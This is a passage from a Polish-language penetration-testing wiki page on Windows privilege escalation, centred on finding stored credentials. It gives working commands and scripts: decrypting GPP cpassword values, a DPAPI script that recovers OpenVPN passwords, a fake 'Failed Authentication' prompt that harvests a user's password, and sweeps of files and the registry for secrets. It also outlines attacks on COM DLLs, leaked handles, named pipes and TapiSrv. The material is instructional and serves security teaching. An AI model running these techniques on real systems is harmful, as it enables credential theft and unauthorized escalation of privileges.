Możesz również wyszukać te pliki za pomocą **metasploit**: _post/windows/gather/enum_unattend_

Przykładowa zawartość:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Kopie zapasowe SAM i SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Dostępne do odczytu pliki kopii zapasowych Windows Imaging (`.wim`) mogą również zawierać zapisane offline gałęzie rejestru `SAM`, `SECURITY` i `SYSTEM`. W pierwszej kolejności sprawdź lokalnie dostępne katalogi kopii zapasowych lub obrazów i przejrzyj **nazwy elementów** obrazu, zanim cokolwiek wyodrębnisz; sama nazwa pliku `.wim` nie dowodzi, że gałęzie rejestru są dostępne, a typowe obrazy `install.wim`, `boot.wim` i obrazy odzyskiwania często okazują się fałszywymi tropami. Udział SMB stanowi osobną ścieżkę dostępu i należy go sprawdzać tylko wtedy, gdy ten udział jest objęty zakresem działań. Zobacz dokumentację Microsoftu: [wskazówki dotyczące obrazów Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) oraz [informacje o plikach gałęzi rejestru](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="dane-uwierzytelniające-do-chmury"></span><span class="translation-source-anchor" id="cloud-credentials"></span>Poświadczenia chmurowe

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### McAfee SiteList.xml

Wyszukaj plik o nazwie **SiteList.xml**

### <span class="translation-source-anchor" id="buforowane-hasło-gpp"></span><span class="translation-source-anchor" id="cached-gpp-password"></span>Hasło zapisane w pamięci podręcznej GPP

Wcześniej dostępna była funkcja umożliwiająca wdrażanie niestandardowych kont administratora lokalnego na grupie komputerów za pomocą preferencji zasad grupy (GPP). Metoda ta miała jednak poważne luki bezpieczeństwa. Po pierwsze, do obiektów zasad grupy (GPO), przechowywanych jako pliki XML w SYSVOL, mógł uzyskać dostęp każdy użytkownik domeny. Po drugie, hasła zawarte w tych GPP, zaszyfrowane algorytmem AES256 przy użyciu publicznie udokumentowanego klucza domyślnego, mógł odszyfrować każdy uwierzytelniony użytkownik. Stanowiło to poważne zagrożenie, ponieważ mogło pozwolić użytkownikom na uzyskanie podwyższonych uprawnień.

Aby ograniczyć to zagrożenie, opracowano funkcję wyszukującą lokalnie zapisane w pamięci podręcznej pliki GPP zawierające niepuste pole „cpassword”. Po znalezieniu takiego pliku funkcja odszyfrowuje hasło i zwraca niestandardowy obiekt PowerShell. Obiekt ten zawiera informacje o GPP i lokalizacji pliku, co pomaga zidentyfikować i usunąć tę lukę bezpieczeństwa.

Wyszukaj te pliki w `C:\ProgramData\Microsoft\Group Policy\history` lub w _**C:\Documents and Settings\All Users\Application Data\Microsoft\Group Policy\history** (w wersjach wcześniejszych niż Windows Vista)_:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Aby odszyfrować cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Uzyskiwanie haseł za pomocą crackmapexec:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Konfiguracja sieciowa IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Przykład pliku web.config z danymi uwierzytelniającymi:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="archiwa-kopii-zapasowych-w-webroot-iis"></span><span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Archiwa kopii zapasowych w katalogu głównym witryny IIS

Stare archiwum ZIP umieszczone bezpośrednio w katalogu głównym udostępnianej witryny może ujawnić wcześniejsze pliki konfiguracyjne i dane uwierzytelniające, które można ponownie wykorzystać. Sprawdź skonfigurowaną fizyczną ścieżkę witryny oraz to, czy archiwum jest rzeczywiście dostępne przez HTTP, zanim uznasz je za ujawnione. Domyślna ścieżka `C:\inetpub\wwwroot` jest tylko jedną z możliwości. Szybka lokalna inwentaryzacja pozwala wyświetlić nazwy i rozmiary bez otwierania archiwów:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Nazwa archiwum nie dowodzi, że zawiera ono sekret ani że odzyskane dane uwierzytelniające zapewniają wyższe uprawnienia.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Dane uwierzytelniające OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Logi

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Poproś o dane uwierzytelniające

Zawsze możesz **poprosić użytkownika o podanie swoich danych uwierzytelniających, a nawet danych uwierzytelniających innego użytkownika**, jeśli sądzisz, że może je znać (pamiętaj, że bezpośrednie **proszenie** klienta o **dane uwierzytelniające** jest naprawdę **ryzykowne**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Możliwe nazwy plików zawierających dane uwierzytelniające**

Znane pliki, które w przeszłości zawierały **hasła** w **postaci jawnego tekstu** lub **Base64**.

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="wariant-listy-nazw-plików-bez-rozszerzenia-password-safe"></span><span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Wariant z listą nazw plików bez rozszerzenia Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Bazy danych Password Safe v3 często mają rozszerzenie `.psafe3`. Traktuj plik o pasującej nazwie jako potencjalny zaszyfrowany sejf; sama jego obecność nie oznacza, że możesz go odczytać, odblokować lub użyć zapisanych w nim danych uwierzytelniających. Sprawdź dostępne profile użytkowników i skonfigurowowane katalogi główne udziałów plików podczas ustalania, gdzie takie pliki są przechowywane.

Możliwy do odczytu plik KeePass `.kdbx` również stanowi jedynie trop wskazujący na zaszyfrowany sejf. Do jego odblokowania potrzebne jest rzeczywiste hasło główne oraz wszelkie skonfigurowane dodatkowe składniki uwierzytelniania, takie jak plik klucza lub konto. Jeśli podczas autoryzowanego przeglądu znajdziesz w jednym z wpisów parę hashy LM:NT, przed rozważeniem [pass-the-hash](../ntlm/README.md#pass-the-hash) sprawdź wskazane konto oraz to, czy hash NT jest aktualny i akceptowany przez usługę NTLM systemu docelowego. Sam wpis w sejfie nie nadaje uprawnień Administrator ani SYSTEM; konieczne są również dostęp do usługi zdalnej, odpowiednie uprawnienia konta oraz ewentualny osobny etap uruchomienia usługi. Inwentaryzacja powinna zawierać ścieżkę do sejfu i informację, czy można go odczytać, a nie wypisywać bazę danych ani zapisane dane uwierzytelniające.

Przeszukaj wszystkie proponowane pliki:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Wariant polecenia wyszukiwania bez rozszerzenia Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Dane uwierzytelniające w Koszu

Sprawdź również Kosz pod kątem znajdujących się w nim danych uwierzytelniających.

Sprawdź dostępne wpisy Kosza w poszukiwaniu usuniętych kopii zapasowych i archiwów konfiguracyjnych, a także plików, których nazwy wprost wskazują na dane uwierzytelniające. Przydatna kopia zapasowa `.7z`, `.zip` lub `.rar` może mieć kilka miesięcy i zwyczajną nazwę pliku. Windows zapisuje pierwotną ścieżkę i czas usunięcia w rekordzie `$I`, a usunięty plik jako powiązany z nim wpis `$R`; przed otwarciem archiwum sprawdź metadane oraz to, czy bieżąca tożsamość ma uprawnienia do odczytu. Widoczność zależy od woluminu, identyfikatora SID użytkownika i uprawnień do plików, więc pusta lista nie dowodzi, że nie istnieje kopia zapasowa, którą można odzyskać. Traktuj nazwę archiwum jako wskazówkę, że warto je sprawdzić, a nie jako dowód, że zawiera prawidłowy sekret.

Dostępny usunięty plik `.pfx` może również stanowić trop związany z **podpisywaniem kodu**. Jeśli zawiera dostępny klucz prywatny, można nim podpisać zmodyfikowany skrypt PowerShell; [PowerShell wymaga certyfikatu do podpisywania kodu z kluczem prywatnym](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), a [reguły wydawcy AppLocker uwzględniają tożsamość podpisującego i zakres reguły](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Uruchomienie skryptu w kontekście innego konta wymaga, aby bieżąca tożsamość mogła zmodyfikować dokładnie ten skrypt, obowiązująca reguła akceptowała wynikowy podpis dla tego skryptu i konta docelowego, a zaplanowane zadanie lub inny mechanizm działający z wyższymi uprawnieniami rzeczywiście go uruchamiał. Sama nazwa pliku `.pfx`, podmiot certyfikatu lub możliwość zapisu do skryptu nie potwierdzają istnienia takiego łańcucha. Przed otwarciem materiału zawierającego klucz prywatny lub uruchomieniem zadania sprawdź metadane, listy ACL, zasady i polecenie wykonywane przez zaplanowane zadanie.

Sprawdź również dostępne bazy danych profili klientów komunikatorów, notatki i odebrane pliki w poszukiwaniu wskazówek dotyczących danych uwierzytelniających. Eksport klucza odzyskiwania BitLocker może być zapisany jako plik HTML lub TXT, czasem wewnątrz archiwum kopii zapasowej o określonej nazwie. Takie materiały mogą umożliwić dostęp do osobnego zaszyfrowanego woluminu danych zawierającego starsze kopie zapasowe; sprawdzaj wolumin i archiwum tylko wtedy, gdy masz do tego upoważnienie. Jeśli kopia zapasowa zawiera `NTDS.dit`, odzyskanie danych uwierzytelniających domeny w trybie offline wymaga również pasującej gałęzi rejestru `SYSTEM`, zgodnie z opisem w [procedurze dotyczącej kopii zapasowych i grup uprzywilejowanych](../active-directory-methodology/privileged-groups-and-token-privileges.md). Same nazwy plików i zablokowany wolumin nie dowodzą, że istnieje działający klucz odzyskiwania lub kopia zapasowa domeny.

Aby **odzyskać hasła** zapisane przez różne programy, możesz skorzystać z: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>W rejestrze

**Inne możliwe klucze rejestru zawierające dane uwierzytelniające**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Wyodrębnij klucze openssh z rejestru.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Historia przeglądarek

Sprawdź bazy danych, w których przechowywane są hasła z **Chrome lub Firefox**.\
Sprawdź bazy danych, w których przechowywane są hasła z **Chrome, Edge lub Firefox**.\
Sprawdź również historię, zakładki i ulubione strony przeglądarek, ponieważ mogą tam być zapisane **hasła**.

W przypadku konwencjonalnego profilu **Default** bieżącego użytkownika w Edge plik `Login Data` znajduje się w katalogu `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, natomiast plik `Local State` znajduje się w nadrzędnym katalogu `User Data`. [Microsoft dokumentuje domyślną lokalizację profilu](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); inny profil lub zasada `UserDataDir` mogą ją zmienić. Sama obecność plików jest tylko wskazówką dotyczącą magazynu poświadczeń: potwierdź, że pliki można odczytać, że dostępny jest kontekst DPAPI właściwego użytkownika lub inny materiał kluczowy, do którego masz uprawnienia, oraz że zapisane dane logowania należą do konta z większymi uprawnieniami. Wyliczenie samych ścieżek nie wymaga otwierania bazy danych ani wyświetlania odszyfrowanych haseł.

W przypadku Firefoxa [Mozilla dokumentuje](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile), że pliki `key4.db` i `logins.json` w profilu stanowią parę: plik klucza i plik zaszyfrowanych danych logowania. Ich obecność jest tylko wskazówką: sprawdź, czy oba pliki można odczytać, czy istnieją zapisane wpisy oraz czy klucz jest chroniony hasłem głównym (Primary Password), zanim uznasz, że poświadczeń można użyć. Jeśli odzyskane poświadczenia należą do konta domenowego, osobno sprawdź efektywne uprawnienia tego konta do zarządzania grupami oraz [uprawnienia grupy do odczytu lub odszyfrowania hasła LAPS](../active-directory-methodology/laps.md); same artefakty przeglądarki nie dowodzą istnienia ścieżki uzyskania uprawnień administratora.

Narzędzia do wyodrębniania haseł z przeglądarek:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Nadpisywanie bibliotek DLL COM**

**Component Object Model (COM)** to technologia wbudowana w system operacyjny Windows, która umożliwia **komunikację** między komponentami oprogramowania napisanymi w różnych językach. Każdy komponent COM jest **identyfikowany za pomocą identyfikatora klasy (CLSID)** i udostępnia funkcje przez jeden lub więcej interfejsów identyfikowanych za pomocą identyfikatorów interfejsu (IID).

Klasy i interfejsy COM są zdefiniowane w rejestrze, odpowiednio pod kluczami **HKEY\CLASSES\ROOT\CLSID** i **HKEY\CLASSES\ROOT\Interface**. Ta gałąź rejestru powstaje przez połączenie **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

W obrębie identyfikatorów CLSID w tej gałęzi rejestru można znaleźć podklucz **InProcServer32**, który zawiera **wartość domyślną** wskazującą **bibliotekę DLL** oraz wartość o nazwie **ThreadingModel**, która może mieć wartość **Apartment** (jednowątkowy), **Free** (wielowątkowy), **Both** (jednowątkowy lub wielowątkowy) albo **Neutral** (neutralny względem wątków).

![Historia przeglądarek - nadpisywanie bibliotek DLL COM: W obrębie identyfikatorów CLSID w tej gałęzi rejestru można znaleźć podklucz InProcServer32, który zawiera wartość domyślną wskazującą bibliotekę DLL oraz wartość...](<../../images/image (729).png>)

Krótko mówiąc, jeśli możesz **nadpisać którąkolwiek z bibliotek DLL**, które zostaną uruchomione, możesz **podnieść swoje uprawnienia**, jeśli tę bibliotekę DLL uruchomi inny użytkownik.

Aby dowiedzieć się, jak atakujący wykorzystują COM Hijacking jako mechanizm utrzymywania dostępu, zobacz:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Ogólne wyszukiwanie haseł w plikach i rejestrze**

**Wyszukiwanie w zawartości plików**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Wyszukaj plik o określonej nazwie**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Przeszukaj rejestr w poszukiwaniu nazw kluczy i haseł**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Narzędzia wyszukujące hasła

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **to wtyczka msf**, którą stworzyłem, aby **automatycznie uruchamiać każdy moduł metasploit POST wyszukujący dane uwierzytelniające** w systemie ofiary.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) automatycznie wyszukuje wszystkie pliki zawierające hasła wymienione na tej stronie.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) to kolejne świetne narzędzie do wydobywania haseł z systemu.

Narzędzie [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) wyszukuje **sesje**, **nazwy użytkowników** i **hasła** zapisane przez różne narzędzia przechowujące te dane w postaci zwykłego tekstu (PuTTY, WinSCP, FileZilla, SuperPuTTY i RDP).

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Ujawnione uchwyty

Wyobraź sobie, że **proces działający jako SYSTEM otwiera nowy proces** (`OpenProcess()`) z **pełnym dostępem**. Ten sam proces **tworzy również nowy proces** (`CreateProcess()`) **z niskimi uprawnieniami, który dziedziczy wszystkie otwarte uchwyty procesu głównego**.\
Jeśli masz wtedy **pełny dostęp do procesu o niskich uprawnieniach**, możesz przejąć **otwarty uchwyt do utworzonego procesu uprzywilejowanego** za pomocą `OpenProcess()` i **wstrzyknąć shellcode**.\
[Przeczytaj ten przykład, aby dowiedzieć się więcej o tym, **jak wykryć i wykorzystać tę podatność**.](leaked-handle-exploitation.md)\
[Przeczytaj ten **inny wpis, aby uzyskać pełniejsze wyjaśnienie, jak testować i wykorzystywać kolejne otwarte uchwyty procesów i wątków dziedziczone przy różnych poziomach uprawnień (nie tylko przy pełnym dostępie)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Podszywanie się pod klienta nazwanego potoku

Segmenty pamięci współdzielonej, określane jako **potoki**, umożliwiają komunikację między procesami i przesyłanie danych.

Windows udostępnia funkcję **nazwanych potoków**, która pozwala niepowiązanym procesom wymieniać dane, nawet między różnymi sieciami. Przypomina to architekturę klient–serwer, w której role określa się jako **serwer nazwanego potoku** i **klient nazwanego potoku**.

Gdy **klient** wysyła dane przez potok, **serwer**, który utworzył ten potok, może **przyjąć tożsamość** **klienta**, jeśli ma niezbędne uprawnienie **SeImpersonate**. Znalezienie **uprzywilejowanego procesu**, który komunikuje się przez potok możliwy do podszycia, daje szansę na **uzyskanie wyższych uprawnień** przez przyjęcie tożsamości tego procesu, gdy połączy się on z utworzonym przez ciebie potokiem. Instrukcje przeprowadzenia takiego ataku znajdziesz [**tutaj**](named-pipe-client-impersonation.md) oraz [**tutaj**](#from-high-integrity-to-system).

Ponadto poniższe narzędzie pozwala **przechwytywać komunikację przez nazwany potok za pomocą narzędzia takiego jak Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **a to narzędzie pozwala wyświetlić listę wszystkich potoków i je przeglądać w poszukiwaniu możliwości eskalacji uprawnień** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Zdalny zapis wartości DWORD przez tapsrv usługi telefonii prowadzący do RCE

Usługa telefonii (TapiSrv) w trybie serwera udostępnia `\\pipe\\tapsrv` (MS-TRP). Zdalny, uwierzytelniony klient może wykorzystać ścieżkę zdarzeń asynchronicznych opartą na mailslotach, aby zamienić `ClientAttach` w dowolny **zapis 4 bajtów** do dowolnego istniejącego pliku, do którego `NETWORK SERVICE` ma uprawnienia zapisu, a następnie uzyskać uprawnienia administratora usługi telefonii i załadować dowolną bibliotekę DLL w kontekście usługi. Pełny przebieg:

- `ClientAttach` z `pszDomainUser` ustawionym na ścieżkę do istniejącego pliku z uprawnieniami zapisu → usługa otwiera go przez `CreateFileW(..., OPEN_EXISTING)` i używa do zapisu zdarzeń asynchronicznych.
- Każde zdarzenie zapisuje kontrolowaną przez atakującego wartość `InitContext` z `Initialize` do tego uchwytu. Zarejestruj aplikację linii za pomocą `LRegisterRequestRecipient` (`Req_Func 61`), wywołaj `TRequestMakeCall` (`Req_Func 121`), pobierz dane przez `GetAsyncEvents` (`Req_Func 0`), a następnie wyrejestruj aplikację i zamknij połączenie, aby powtarzać przewidywalne zapisy.
- Dodaj siebie do `[TapiAdministrators]` w `C:\Windows\TAPI\tsec.ini`, połącz się ponownie, a następnie wywołaj `GetUIDllName` z dowolną ścieżką do biblioteki DLL, aby wykonać `TSPI_providerUIIdentify` jako `NETWORK SERVICE`.

Więcej szczegółów:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Różne

### <span class="translation-source-anchor" id="rozszerzenia-plików-które-mogą-uruchamiać-kod-w-windows"></span><span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Rozszerzenia plików, które mogą uruchamiać programy w Windows

Zajrzyj na stronę **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="nadużywanie-handlerów-protokołów--shellexecute-przez-renderery-markdown"></span><span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Nadużycie obsługi protokołów / ShellExecute przez renderery Markdown

Klikalne linki Markdown przekazywane do `ShellExecuteExW` mogą uruchamiać niebezpieczne mechanizmy obsługi URI (`file:`, `ms-appinstaller:` lub dowolnego zarejestrowanego schematu) i wykonywać pliki kontrolowane przez atakującego z uprawnieniami bieżącego użytkownika. Zobacz:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitorowanie-wierszy-poleceń-pod-kątem-haseł"></span><span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Monitorowanie wierszy poleceń w poszukiwaniu haseł**

Po uzyskaniu powłoki z uprawnieniami użytkownika możesz natrafić na zaplanowane zadania lub inne uruchamiane procesy, które **przekazują dane uwierzytelniające w wierszu poleceń**. Poniższy skrypt przechwytuje wiersze poleceń procesów co dwie sekundy i porównuje bieżący stan z poprzednim, wypisując wszystkie różnice.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Wykradanie haseł z procesów

